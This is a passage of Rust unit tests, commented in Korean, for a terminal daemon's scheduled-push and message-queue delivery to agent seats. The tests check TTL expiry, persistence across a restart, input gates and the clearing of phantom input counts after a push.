        assert_eq!(r["ok"], json!(true), "CLI send-key --queued 가 거절됐다: {r}");
        assert_eq!(queue(&s).len(), 52);
        // 노브 0(HEAD) — 종전 U8 P1 상한 100(무회귀 핀).
        {
            let _k = HKnobGuard::set(&[("CYS_MACHINE_INJECT_HOLD", "0")]);
            assert_eq!(deliver_push(&d, &periodic("hb-x", 5), s.id, "[heartbeat] HEAD", None), Ok("queued(modal)"));
        }
        done(&s);
    }

    /// [H2] 주기 잡 우회 항목 TTL = min(주기, 데몬 기본) · 원샷(at)은 Some(0)(만료 없음 · R3SH-5) · 일일(time)은 None(데몬 기본 6h). 만료분은 만료 큐로 가고
    /// 다음 회차는 새 항목으로 다시 적재된다(대기가 1회분으로 묶인다).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_periodic_ttl_le_period_oneshot_default() {
        let (d, s) = rig("h2-ttl");
        h_paint(&s, H_DRAFT_SCREEN);
        assert_eq!(deliver_push(&d, &periodic("p5", 5), s.id, "[heartbeat] 1회차", None), Ok("queued(gate:draft)"));
        assert_eq!(deliver_push(&d, &periodic("p999", 999), s.id, "[heartbeat] 긴 주기", None), Ok("queued(gate:draft)"));
        let at = job(json!({"id": "wake", "at": 1_900_000_000i64, "action": "push", "to": "master", "text": "x"}));
        assert_eq!(deliver_push(&d, &at, s.id, "[wakeup] 원샷", None), Ok("queued(gate:draft)"));
        let daily = job(json!({"id": "daily", "time": "09:00", "action": "push", "to": "master", "text": "x"}));
        assert_eq!(deliver_push(&d, &daily, s.id, "[schedule daily] 일일", None), Ok("queued(gate:draft)"));
        let q = queue(&s);
        let ttl: Vec<Option<u64>> = q.iter().map(|e| e.ttl_secs).collect();
        // ★(R3SH-5 ①) 원샷(at)은 만료 없음(0) — 발화 뒤 파일에서 지워져 다시 오지 않는 wake 가 6h 뒤 조용히 사라지지 않게.
        assert_eq!(ttl, vec![Some(300), Some(6 * 3600), Some(0), None], "주기 TTL ≤ 주기 · 원샷 = 만료 없음 · 일일 = 데몬 기본");
        // 1회차가 주기를 넘기면 만료 큐로 간다(활성 머리에 두지 않는다).
        s.pending_queue.lock().unwrap()[0].enqueued_at = now_epoch() - 301.0;
        crate::governance::queue_expiry_pass(&d);
        let q = queue(&s);
        assert_eq!(q.len(), 3, "주기를 넘긴 우회 항목이 활성 큐에 남았다");
        assert!(s.expired_queue.lock().unwrap().iter().any(|e| e.from.as_deref() == Some("schedule:p5")));
        // 다음 회차는 새 문안으로 새 항목.
        assert_eq!(deliver_push(&d, &periodic("p5", 5), s.id, "[heartbeat] 2회차", None), Ok("queued(gate:draft)"));
        assert_eq!(queue(&s).last().map(|e| e.text.clone()), Some("[heartbeat] 2회차".into()));
        done(&s);
    }

    /// [H2 ③ 재기동 뒤 처리] 우회 항목은 WAL 에 영속된다 — 데몬이 재기동하면 같은 역할 좌석으로 재홈되고
    /// TTL·발신 라벨·경로 태그가 그대로 살아 있다(유실 0 · 스키마 변경 0 · ttl_secs 는 WP-5 필드).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_diverted_item_survives_daemon_restart() {
        let (d, s) = rig("h2-restart");
        h_paint(&s, H_DRAFT_SCREEN);
        assert_eq!(deliver_push(&d, &periodic("hb-r", 5), s.id, "[heartbeat] 재기동 전", None), Ok("queued(gate:draft)"));
        assert!(d.queue_wal_durable(), "WAL 영속 실패");
        let id = queue(&s)[0].id.clone();
        done(&s);
        // 같은 소켓 경로로 새 데몬(재기동) — 복원분을 새 master 좌석으로 재홈.
        let d2 = Daemon::new(d.socket_path.clone());
        let m2 = d2
            .create_surface(None, Some("sleep 30".into()), None, Some("master".into()), 24, 80)
            .expect("새 master 좌석");
        d2.roles.lock().unwrap().insert("master".into(), m2.id);
        d2.surfaces.lock().unwrap().insert(m2.id, m2.clone());
        assert!(d2.rehome_restored_queue() >= 1, "복원분이 재홈되지 않았다");
        let q2 = queue(&m2);
        let e = q2.iter().find(|e| e.id == id).expect("재기동 뒤 우회 항목이 사라졌다");
        assert_eq!(e.ttl_secs, Some(300), "TTL 이 복원에서 사라졌다");
        assert_eq!(e.origin, "schedule");
        assert_eq!(e.from.as_deref(), Some("schedule:hb-r"));
        assert_eq!(e.text, "[heartbeat] 재기동 전");
        let _ = m2.child.lock().unwrap().kill();
    }

    /// [노브] CYS_MACHINE_INJECT_HOLD=0 · 목록에서 schedule 제외 → HEAD 동작(초안 위 직접 주입 · 모달 우회 TTL 없음).
    #[test]
    fn h2_knob_off_is_head_identical() {
        let (d, s) = rig("h2-knob");
        let j = periodic("hb", 5);
        for knob in ["0", "channel,ceo,supervisor,takeover"] {
            let _k = HKnobGuard::set(&[("CYS_MACHINE_INJECT_HOLD", knob)]);
            h_paint(&s, H_DRAFT_SCREEN);
            assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] HEAD", None), Ok("pushed"), "{knob}");
            settle();
            h_paint(&s, cys::first_run_gates::fixtures::LIVE_PERMISSION_PROMPT);
            assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] HEAD 모달", None), Ok("queued(modal)"), "{knob}");
            let last = queue(&s).last().cloned().expect("모달 우회 항목");
            assert_eq!(last.ttl_secs, None, "{knob}: HEAD 모달 우회는 TTL 을 싣지 않는다(데몬 기본 6h)");
            d.paused.store(true, Ordering::Relaxed);
            h_paint(&s, H_IDLE_SCREEN);
            assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] HEAD pause", None), Ok("pushed"), "{knob}: HEAD 는 pause 를 여기서 보지 않았다");
            d.paused.store(false, Ordering::Relaxed);
            settle();
        }
        done(&s);
    }
}

// ═══════════ ★(0.14.43 · C8) 스케줄 직접 push(inject_on) 인계 뒤 입력줄 계수 계상 ═══════════
//
// 계약: 직접 push 인계(`try_send`)에 성공하면 큐 배달 인계와 같은 규약으로 미제출 계수를 0 으로 계상한다(`input_gate` 안 · 세대 +1) —
// 유령 계수(v2 좌석의 단독 Esc 등)가 하트비트 push 뒤에도 남아 그 좌석의 큐 배달을 `input_pending` 으로 막던 것의 수리. 게이트(보류·전환)는 무변경.
#[cfg(test)]
mod c8_push_counts_submit_tests {
    use super::*;
    use crate::governance::{
        h_ledger_count, h_paint, queue_block_diag, queue_remedy, HKnobGuard, InputOrigin, PendingInputModel,
        BLOCKED_INPUT_PENDING, H_DRAFT_SCREEN, H_IDLE_SCREEN,
    };
    use serde_json::json;
    use std::sync::atomic::Ordering;

    /// 마커 좌석(master · claude) — H2 검체와 같은 장비. 틱 표식(`lone_key_exempt`)이 거짓이라 **v2 좌석**이다(유령 계수가 생긴다).
    fn rig(tag: &str) -> (Arc<Daemon>, Arc<crate::state::Surface>) {
        rig_cmd(tag, "sleep 30")
    }

    /// `rig` 의 명령 지정판 — 자식을 죽여 PTY EOF(→ writer 종료)를 보려는 검체는 `exec sleep` 로 셸이 자식을 남기지 않게 한다.
    fn rig_cmd(tag: &str, cmd: &str) -> (Arc<Daemon>, Arc<crate::state::Surface>) {
        crate::delivery::tests::isolate_state_dir_for_thread(tag);
        let daemon = super::tests::test_daemon();
        let s = daemon
            .create_surface(None, Some(cmd.into()), None, Some("master".into()), 24, 80)
            .expect("좌석");
        daemon.roles.lock().unwrap().insert("master".into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        std::thread::sleep(std::time::Duration::from_millis(300));
        (daemon, s)
    }

    fn job(v: serde_json::Value) -> Job {
        serde_json::from_value(v).expect("잡")
    }

    fn periodic(id: &str, every: u64) -> Job {
        job(json!({"id": id, "every_minutes": every, "action": "push", "to": "master", "text": "x"}))
    }

    fn queue(s: &Arc<crate::state::Surface>) -> Vec<crate::state::QueueEntry> {
        s.pending_queue.lock().unwrap().iter().cloned().collect()
    }

    fn events(d: &Arc<Daemon>, name: &str) -> Vec<serde_json::Value> {
        d.bus.tail(5000).into_iter().filter(|e| e["name"] == name).collect()
    }

    fn blocked_reason(s: &Arc<crate::state::Surface>) -> String {
        s.queue_blocked.lock().unwrap().as_ref().map(|(w, _)| w.clone()).unwrap_or_default()
    }

    fn done(s: &Arc<crate::state::Surface>) {
        let _ = s.child.lock().unwrap().kill();
    }

    /// 직접 주입 뒤 writer(본문 → 500ms → CR)와 PTY 에코가 끝나기를 기다린다 — 다음 화면을 그리기 전에.
    fn settle() {
        std::thread::sleep(std::time::Duration::from_millis(900));
    }

    /// 이 좌석의 `(미제출 계수, 사람 몫 raw)` — 사람 몫은 진단의 `min(계수)` 접힘 **전** 원값이다(정규화까지 잰다).
    fn counts(s: &Arc<crate::state::Surface>) -> (u64, u64) {
        (s.pending_input_bytes.load(Ordering::Relaxed), s.pending_input.lock().unwrap().human)
    }

    /// v2 좌석의 유령 계수 — 사람의 단독 Esc 1회(글자는 없다)가 계수 1 · 사람 1 로 남는다(`CYS_PENDING_INPUT_MODEL=v2`·윈도우의 실측 모양).
    fn make_ghost(s: &Arc<crate::state::Surface>) {
        assert_eq!(s.pending_input_model(), PendingInputModel::V2, "전제: 틱 표식 없는 좌석 = v2");
        let n = s.apply_pending_input(b"\x1b", InputOrigin::Human);
        assert_eq!((n.count, n.human), (1, 1), "전제: v2 단독 Esc = 유령 계수 1(사람 1): {n:?}");
        assert_eq!(counts(s), (1, 1));
    }

    /// [C8 본체] v2 좌석의 유령 계수(1 · 사람 1)가 있는 유휴 좌석에 직접 push → 계수 0(사람 몫 0 · 세대 증가) · `schedule.push_cleared_pending`
    /// 정확히 1건 · 그 뒤 큐 틱이 `input_pending` 없이 배달한다(진단도 같은 사실을 읽는다).
    /// RED(수정 전): push 뒤에도 계수 1 · 이벤트 0 · 큐 틱이 `input_pending` 으로 계속 보류.
    #[test]
    fn c8_push_clears_ghost_count_then_queue_tick_delivers_without_input_pending() {
        let _g = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let (d, s) = rig("c8-ghost");
        h_paint(&s, H_IDLE_SCREEN);
        make_ghost(&s);
        // 대조(수정 전과 같은 사실) — 유령 계수가 큐 배달을 막는다. 진단(읽기만)도 같은 사실을 말한다(처방 = 유령 계수).
        let diag = queue_block_diag(&d, &s);
        assert_eq!((diag.pending_input_bytes, diag.pending_input_human_bytes, diag.input_model), (1, 1, "v2"));
        assert_eq!(diag.draft_visible, Some(false), "전제: 화면은 빈 입력줄이다");
        assert_eq!(queue_remedy(BLOCKED_INPUT_PENDING, &diag).0, "phantom_count", "전제: 유령 계수 처방이 서는 모양");
        let entry = d.next_queue_entry("[보고] 큐 항목".into(), None, "test");
        s.pending_queue.lock().unwrap().push_back(entry);
        crate::governance::h_queue_tick(&d);
        assert_eq!(queue(&s).len(), 1, "전제: 유령 계수가 큐 배달을 막는다");
        assert_eq!(blocked_reason(&s), BLOCKED_INPUT_PENDING, "전제: 막힘 사유 = input_pending");
        // push — 게이트(H0)는 계수 단독을 관측 불능으로 보므로(화면은 빈 줄) 종전대로 직접 주입이다.
        let gen0 = s.input_gen.load(Ordering::Acquire);
        let j = periodic("hb-c8", 5);
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None), Ok("pushed"));
        assert_eq!(h_ledger_count(&d, "schedule"), 1, "직접 주입 원장");
        // 계상 — 큐 인계 지점과 같은 규약(미러 0 · 세대 +1) + 사람 몫도 0.
        assert_eq!(counts(&s), (0, 0), "push 뒤에도 유령 계수가 남았다(큐 배달이 계속 input_pending 으로 막힌다)");
        assert!(s.input_gen.load(Ordering::Acquire) > gen0, "세대(input_gen)가 오르지 않았다 — 큐 인계 지점의 규약");
        let evs = events(&d, "schedule.push_cleared_pending");
        assert_eq!(evs.len(), 1, "관측 이벤트는 정확히 1건: {evs:?}");
        let ev = &evs[0];
        assert_eq!(ev["category"], json!("schedule"));
        assert_eq!(ev["surface_id"], json!(s.id));
        assert_eq!(ev["payload"]["surface_ref"], json!(cys::surface_ref(s.id)));
        assert_eq!(ev["payload"]["prev_bytes"], json!(1));
        assert_eq!(ev["payload"]["prev_human_bytes"], json!(1));
        assert_eq!(ev["payload"]["job"], json!("hb-c8"));
        let name = ev["name"].as_str().expect("이름");
        assert!(!crate::alert_route::routable(name), "관측 이벤트가 라우팅 대상이다(CSO 좌석 입력으로 샌다)");
        assert!(!name.starts_with(crate::alert_route::ALERT_ENGINE_PREFIX), "alert. 접두 금지");
        assert_ne!(name, "queue.input_pending_reset", "다른 이름이어야 한다");
        // 다음 틱 — 직접 주입의 붙여넣기 → CR 과 에코가 끝난 뒤 유휴 화면에서 큐 틱이 입력줄 점유 없이 배달한다.
        settle();
        h_paint(&s, H_IDLE_SCREEN);
        let diag = queue_block_diag(&d, &s);
        assert_eq!((diag.pending_input_bytes, diag.pending_input_human_bytes), (0, 0), "진단이 여전히 유령 계수를 읽는다");
        crate::governance::h_queue_tick(&d);
        assert!(queue(&s).is_empty(), "push 뒤 큐 틱이 배달하지 못했다(blocked={:?})", blocked_reason(&s));
        assert_eq!(blocked_reason(&s), "", "낡은 input_pending 사유가 남았다");
        assert_eq!(
            events(&d, "queue.input_pending_reset").len(),
            0,
            "stale 리셋 경로가 아니라 push 의 계상으로 풀려야 한다"
        );
        done(&s);
    }

    /// [C8] 계수가 이미 0 인 좌석에 push → 이벤트 0건(0→0 은 사실이 바뀐 게 아니다) · 계수·사람 몫 0 · 주입은 종전대로.
    #[test]
    fn c8_push_on_zero_count_seat_emits_no_event() {
        let (d, s) = rig("c8-zero");
        h_paint(&s, H_IDLE_SCREEN);
        assert_eq!(counts(&s), (0, 0), "전제");
        assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 5분 보고", None), Ok("pushed"));
        assert_eq!(counts(&s), (0, 0));
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "0→0 인데 이벤트가 났다");
        assert_eq!(h_ledger_count(&d, "schedule"), 1, "주입 자체는 종전대로");
        done(&s);
    }

    /// [C8 노브] `CYS_SCHEDULE_PUSH_COUNTS_SUBMIT=0` → 계수 유지(종전 · 세대도 무접촉) · 이벤트 0건 · 주입은 그대로. 노브를 되돌리면(기본 켬) 같은 좌석의 같은 유령 계수가 풀린다(대조).
    #[test]
    fn c8_knob_zero_keeps_the_count_and_emits_nothing() {
        let (d, s) = rig("c8-knob");
        h_paint(&s, H_IDLE_SCREEN);
        make_ghost(&s);
        let gen0 = s.input_gen.load(Ordering::Acquire);
        {
            let _k = HKnobGuard::set(&[("CYS_SCHEDULE_PUSH_COUNTS_SUBMIT", "0")]);
            assert!(!schedule_push_counts_submit(), "덮개 0 이 읽히지 않는다");
            assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 노브 0", None), Ok("pushed"));
        }
        assert_eq!(counts(&s), (1, 1), "노브 0 인데 계수를 건드렸다(종전 = 무접촉)");
        assert_eq!(s.input_gen.load(Ordering::Acquire), gen0, "노브 0 인데 세대가 올랐다");
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "노브 0 인데 이벤트가 났다");
        assert_eq!(h_ledger_count(&d, "schedule"), 1, "주입 자체는 종전대로");
        // 대조 — 노브 기본(켬): 같은 좌석·같은 유령 계수가 풀린다.
        settle();
        h_paint(&s, H_IDLE_SCREEN);
        assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 노브 기본", None), Ok("pushed"));
        assert_eq!(counts(&s), (0, 0));
        assert_eq!(events(&d, "schedule.push_cleared_pending").len(), 1);
        done(&s);
    }

    /// [C8 노브 파서] 순수 파서는 **앞뒤 공백을 걷은 값이 `"0"`** 일 때만 끈다(★R1F-IN n-2: 같은 판의 다른 두 노브처럼 trim — 종전 검체는 정확히 `"0"` 만 끔으로 고정해 `"0 "` 가 조용히 켜진 채 남았다) —
    /// 미설정·빈 값·그 밖의 값은 켬. env 래퍼는 덮개(검체)·프로세스 env 를 호출마다 읽는다.
    #[test]
    fn c8_knob_parser_turns_off_only_on_zero_after_trimming_whitespace() {
        assert!(schedule_push_counts_submit_from_env(None), "미설정 = 켬(기본)");
        assert!(!schedule_push_counts_submit_from_env(Some("0")));
        // ★R1F-IN n-2 — 앞뒤 공백(탭·개행 포함)을 걷은 값이 `0` 이면 끈다.
        for v in [" 0", "0 ", " 0 ", "\t0\n", "  0\t"] {
            assert!(!schedule_push_counts_submit_from_env(Some(v)), "{v:?} 는 공백을 걷으면 0 — 끄는 값이다");
        }
        for v in ["", "1", "on", "off", "false", "no", "00", "2", "true", "OFF", " ", "0 0", "-0", "+0"] {
            assert!(schedule_push_counts_submit_from_env(Some(v)), "{v:?} 는 끄는 값이 아니다");
        }
        // 래퍼 — 호출마다 읽는다(덮개 변경이 곧바로 반영 = 1회 캐시 아님).
        for (v, want) in [("0", false), ("1", true), ("0", false), ("", true)] {
            let _k = HKnobGuard::set(&[("CYS_SCHEDULE_PUSH_COUNTS_SUBMIT", v)]);
            assert_eq!(schedule_push_counts_submit(), want, "{v:?}");
        }
        if std::env::var_os("CYS_SCHEDULE_PUSH_COUNTS_SUBMIT").is_none() {
            assert!(schedule_push_counts_submit(), "env 미설정 = 켬");
        }
    }

    /// [R1F-IN ⓐ] 직접 push 인계 계상은 **잠정 Esc 면제 표식**(leaf `esc_exempt_pgid` + 원자 미러)도 같은 임계영역에서 내린다 — 계수가 0→0 이어도(이미 제출된 줄 뒤에 에이전트가 전경에서 사라졌을 때
    /// 틱의 되돌리기가 헛 계수를 세우지 않게). 노브가 꺼졌으면(공백 낀 `" 0 "` 도 끔 — n-2) 계수·표식 모두 무접촉(종전). 표식은 사람의 단독 Esc 를 에이전트 전경 그룹 밑에서 면제한 상태를 직접 세워 재현한다.
    #[cfg(unix)]
    #[test]
    fn r1f_in_push_handoff_lowers_the_esc_exempt_marker_and_knob_off_leaves_it() {
        let (d, s) = rig("r1f-in-push");
        h_paint(&s, H_IDLE_SCREEN);
        let marker = || (s.pending_input.lock().unwrap().esc_exempt_pgid, s.esc_exempt_pgid.load(Ordering::Relaxed));
        s.pending_input.lock().unwrap().esc_exempt_pgid = 4242;
        s.esc_exempt_pgid.store(4242, Ordering::Relaxed);
        {
            let _k = HKnobGuard::set(&[("CYS_SCHEDULE_PUSH_COUNTS_SUBMIT", " 0 ")]);
            assert!(!schedule_push_counts_submit(), "공백 낀 0 도 끔(n-2)");
            assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 노브 끔", None), Ok("pushed"));
        }
        assert_eq!(marker(), (4242, 4242), "노브 끔 = 계수·표식 무접촉(종전)");
        settle();
        h_paint(&s, H_IDLE_SCREEN);
        assert_eq!(counts(&s), (0, 0), "전제: 계수 0 인 좌석(표식만 서 있다)");
        let gen0 = s.input_gen.load(Ordering::Acquire);
        assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 노브 기본", None), Ok("pushed"));
        assert_eq!(marker(), (0, 0), "인계 계상이 잠정 Esc 면제 표식을 내려야 한다(leaf·미러)");
        assert!(s.input_gen.load(Ordering::Acquire) > gen0, "세대는 종전대로 오른다");
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "계수 0→0 이라 종전대로 이벤트 없음");
        done(&s);
    }

    /// [C8 인계 실패] `try_send` 실패(채널 가득 · writer 종료) → 계수·사람 몫·세대 유지 · 이벤트 0건 · Err 는 종전 문구 그대로.
    /// (RED 돌연변이 M1 = 실패에도 계수를 0 으로 → 이 검체가 적색.)
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 ConPTY 는 자식이 끝나도 출력 파이프를 닫지 않는다 — reader EOF 로 좌석 종료를 아는 경로는 유닉스 전제")]
    fn c8_handoff_failure_leaves_the_count_untouched() {
        use crate::state::WriteReq;
        use std::sync::mpsc::TrySendError;
        // (가) 채널 가득 — writer 를 5s 재워(DataAfter) 뒤 요청이 쌓이게 한 뒤 용량(128)을 채운다.
        let (d, s) = rig("c8-full");
        h_paint(&s, H_IDLE_SCREEN);
        make_ghost(&s);
        s.write_tx.send(WriteReq::DataAfter { bytes: Vec::new(), delay_ms: 5_000 }).expect("writer");
        std::thread::sleep(std::time::Duration::from_millis(150)); // writer 가 집어 자리에 들도록
        for i in 0..128 {
            s.write_tx.try_send(WriteReq::Data(Vec::new())).unwrap_or_else(|_| panic!("채널 채우기 #{i}"));
        }
        assert!(
            matches!(s.write_tx.try_send(WriteReq::Data(Vec::new())), Err(TrySendError::Full(_))),
            "전제: 채널이 가득 찼다"
        );
        let gen0 = s.input_gen.load(Ordering::Acquire);
        let err = deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 가득", None)
            .expect_err("가득 찬 채널에 인계가 성공했다");
        assert!(err.contains("write channel full"), "{err}");
        assert_eq!(counts(&s), (1, 1), "쓰이지 않았는데 계수를 0 으로 계상했다(채널 가득)");
        assert_eq!(s.input_gen.load(Ordering::Acquire), gen0, "쓰이지 않았는데 세대가 올랐다");
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "쓰이지 않았는데 이벤트가 났다");
        done(&s);
        // (나) writer 종료 — 자식이 끝나 reader EOF → writer 루프가 끝나 수신자가 사라진다(`exec` 라 셸이 자식을 남기지 않는다).
        let (d2, s2) = rig_cmd("c8-closed", "exec sleep 30");
        h_paint(&s2, H_IDLE_SCREEN);
        make_ghost(&s2);
        done(&s2);
        let t0 = std::time::Instant::now();
        while !s2.exited.load(Ordering::Relaxed) {
            assert!(t0.elapsed() < std::time::Duration::from_secs(10), "전제 실패: reader 가 자식 종료(EOF)를 보지 못했다");
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        // writer 루프는 **유휴 200ms** 뒤에야 stop 표식을 본다 — 요청을 쉼 없이 보내면 그 시험이 영영 오지 않으므로 드문 간격으로만 닫힘을 확인한다.
        let t1 = std::time::Instant::now();
        loop {
            std::thread::sleep(std::time::Duration::from_millis(450));
            if matches!(s2.write_tx.try_send(WriteReq::Data(Vec::new())), Err(TrySendError::Disconnected(_))) {
                break;
            }
            assert!(t1.elapsed() < std::time::Duration::from_secs(10), "전제 실패: writer 가 끝나지 않았다");
        }
        let gen0 = s2.input_gen.load(Ordering::Acquire);
        let err = deliver_push(&d2, &periodic("hb", 5), s2.id, "[heartbeat] 종료", None)
            .expect_err("종료된 writer 에 인계가 성공했다");
        assert!(err.contains("writer closed"), "{err}");
        assert_eq!(counts(&s2), (1, 1), "쓰이지 않았는데 계수를 0 으로 계상했다(writer 종료)");
        assert_eq!(s2.input_gen.load(Ordering::Acquire), gen0);
        assert!(events(&d2, "schedule.push_cleared_pending").is_empty());
    }

    /// [C8 게이트 불변] 사람 키 직후(30s 창) · 화면 초안 · 모달 전경 · kill-switch — 종전처럼 직접 주입하지 않고(큐로 전환 · Err) **계수는 그대로**다. 이벤트·원장 0.
    /// (기존 H0/H2 검체가 판정 자체를 이미 핀한다 — 여기서는 전환·거부가 계수를 건드리지 않음을 잰다.)
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn c8_diverted_or_refused_pushes_keep_the_count_gates_unchanged() {
        let (d, s) = rig("c8-gates");
        make_ghost(&s);
        // ⓐ 사람 키 직후 10s → 큐로 전환
        h_paint(&s, H_IDLE_SCREEN);
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(10));
        assert_eq!(deliver_push(&d, &periodic("hb-h", 5), s.id, "[heartbeat] a", None), Ok("queued(gate:human)"));
        assert_eq!(counts(&s), (1, 1), "사람 키 직후 전환이 계수를 건드렸다");
        // ⓑ 화면에 초안이 보인다(사람 몫 1 이라 기계 잔여가 아니다) → 큐로 전환
        *s.last_human_input.lock().unwrap() = None;
        h_paint(&s, H_DRAFT_SCREEN);
        assert_eq!(deliver_push(&d, &periodic("hb-d", 5), s.id, "[heartbeat] b", None), Ok("queued(gate:draft)"));
        assert_eq!(counts(&s), (1, 1), "화면 초안 전환이 계수를 건드렸다");
        // ⓒ 모달(질문·선택 창) 전경 → 큐로 전환
        h_paint(&s, cys::first_run_gates::fixtures::LIVE_PERMISSION_PROMPT);
        assert_eq!(deliver_push(&d, &periodic("hb-m", 5), s.id, "[heartbeat] c", None), Ok("queued(modal)"));
        assert_eq!(counts(&s), (1, 1), "모달 전환이 계수를 건드렸다");
        // ⓓ kill-switch(틱과 push 사이의 늦은 pause) → Err(delivery_frozen)
        h_paint(&s, H_IDLE_SCREEN);
        d.paused.store(true, Ordering::Relaxed);
        let err = deliver_push(&d, &periodic("hb-p", 5), s.id, "[heartbeat] d", None).expect_err("pause 중 주입");
        assert!(err.starts_with("delivery_frozen"), "{err}");
        d.paused.store(false, Ordering::Relaxed);
        assert_eq!(counts(&s), (1, 1), "pause 거부가 계수를 건드렸다");
        assert_eq!(queue(&s).len(), 3, "전환 항목 3(사람·초안·모달)");
        assert_eq!(h_ledger_count(&d, "schedule"), 0, "직접 주입 0");
        assert!(events(&d, "schedule.push_cleared_pending").is_empty(), "전환·거부에서 이벤트가 났다");
        done(&s);
    }

    /// [C8 비라우팅] `schedule.push_cleared_pending` 은 경보가 아니다 — `alert_route::routable` 에 걸리지 않고(CSO 좌석 입력으로 새는 폭주 통로 금지 · `alert.` 접두 금지),
    /// 요약 재료도 되지 않는다. 선례: `usage.alert_resolved`(B3). 기존 라우팅 이름은 그대로 라우팅된다(대조).
    #[test]
    fn c8_push_cleared_pending_is_observation_only_never_routed() {
        let name = "schedule.push_cleared_pending";
        assert!(!crate::alert_route::routable(name), "관측 이벤트가 라우팅 대상이다");
        assert!(!name.starts_with(crate::alert_route::ALERT_ENGINE_PREFIX));
        assert!(!crate::alert_route::routable("queue.input_pending_reset"), "대조: 종전 리셋 이벤트도 비라우팅");
        let ev = json!({"name": name, "surface_id": 2, "payload": {"surface_ref": "surface:2", "prev_bytes": 1,
                        "prev_human_bytes": 1, "job": "heartbeat-5m"}});
        assert!(crate::alert_route::summarize(&ev).is_none(), "관측 이벤트가 라우팅 요약 재료가 됐다");
        for n in ["queue.starved", "queue.depth_high", "alert.rate_limit", "watchdog.load_high"] {
            assert!(crate::alert_route::routable(n), "대조: 라우팅 이름 {n} 이 막혔다");
        }
    }

    /// [C8 자가치유 확장] 기계 잔여(검증 발신자 본문 · 계수 n · 사람 0 · owner 각인)가 남은 좌석에 H2 가 종전대로 직접 주입(병합 제출)하면 계수가 0 이 되고
    /// owner 각인은 세대 변화로 무효가 된다 — 이벤트는 사람 몫 0 으로 1건. (종전: 병합 제출됐는데도 계수 n 이 남아 큐가 다음 stale 리셋까지 input_pending.)
    #[test]
    fn c8_machine_residue_push_clears_count_and_invalidates_owner() {
        let (d, s) = rig("c8-residue");
        s.apply_pending_input(b"WORKER-REPORT residue text", InputOrigin::Machine);
        s.mark_pending_owner(9);
        assert!(s.pending_owner().is_some(), "전제: owner 각인");
        let n = s.pending_input_bytes.load(Ordering::Relaxed);
        assert_eq!(n, 26, "전제: 잔여 26바이트");
        h_paint(&s, &crate::governance::h_residue_screen("WORKER-REPORT residue text"));
        assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] 5분 보고", None), Ok("pushed"));
        assert_eq!(counts(&s), (0, 0), "병합 제출했는데 기계 잔여 계수가 남았다");
        assert!(s.pending_owner().is_none() && s.pending_input_owner().is_none(), "owner 각인이 세대 변화로 무효가 되지 않았다");
        let evs = events(&d, "schedule.push_cleared_pending");
        assert_eq!(evs.len(), 1, "{evs:?}");
        assert_eq!(evs[0]["payload"]["prev_bytes"], json!(26));
        assert_eq!(evs[0]["payload"]["prev_human_bytes"], json!(0), "기계 잔여의 사람 몫은 0");
        done(&s);
    }

    /// [C8 임계영역 · 행동] 인계+계상은 `input_gate` 를 쥔 쪽(직접 send)이 끝난 **뒤**에 일어난다 — 게이트를 쥔 동안 push 는 지나가지 못하고(계수·세대 무변),
    /// 놓으면 그 사이 올라간 직접 send 의 계수까지 제출(0)로 계상한다(소스 핀의 행동 짝). 계상이 게이트 밖이었다면 직접 send 의 계수를 덮어쓰거나 앞질러 계상한다.
    /// 게이트를 쥔 호출자가 없다는 전제(재진입 없음)는 소스 핀이 재고, 놓은 뒤 push 가 **끝까지 돌아 나오는 것**(교착 없음)은 여기서 잰다.
    #[test]
    fn c8_inject_on_waits_for_the_input_gate_held_by_a_direct_send() {
        let (d, s) = rig("c8-gate-wait");
        h_paint(&s, H_IDLE_SCREEN);
        // 직접 send(`send_text`)는 게이트 안에서 본문을 쓰고 계수를 올린다 — 여기서는 계수를 올린 채 게이트를 쥐고 있는다.
        let gate = s.input_gate.lock().unwrap();
        s.apply_pending_input(b"abc", InputOrigin::Machine);
        let gen0 = s.input_gen.load(Ordering::Acquire);
        let (d2, s2) = (Arc::clone(&d), Arc::clone(&s));
        let pusher = std::thread::spawn(move || {
            // 원장 선기록은 스레드 로컬 격리 상태 디렉터리를 쓴다 — 이 스레드도 새 격리를 쥔다.
            crate::delivery::tests::isolate_state_dir_for_thread("c8-gate-wait-pusher");
            inject_on(&d2, &s2, "[heartbeat] 게이트 대기", None, None)
        });
        std::thread::sleep(std::time::Duration::from_millis(400));
        assert!(!pusher.is_finished(), "게이트를 쥔 동안 push 가 지나갔다 — 인계·계상이 임계영역 밖이다");
        assert_eq!(s.pending_input_bytes.load(Ordering::Relaxed), 3, "게이트를 쥔 동안 계수가 바뀌었다");
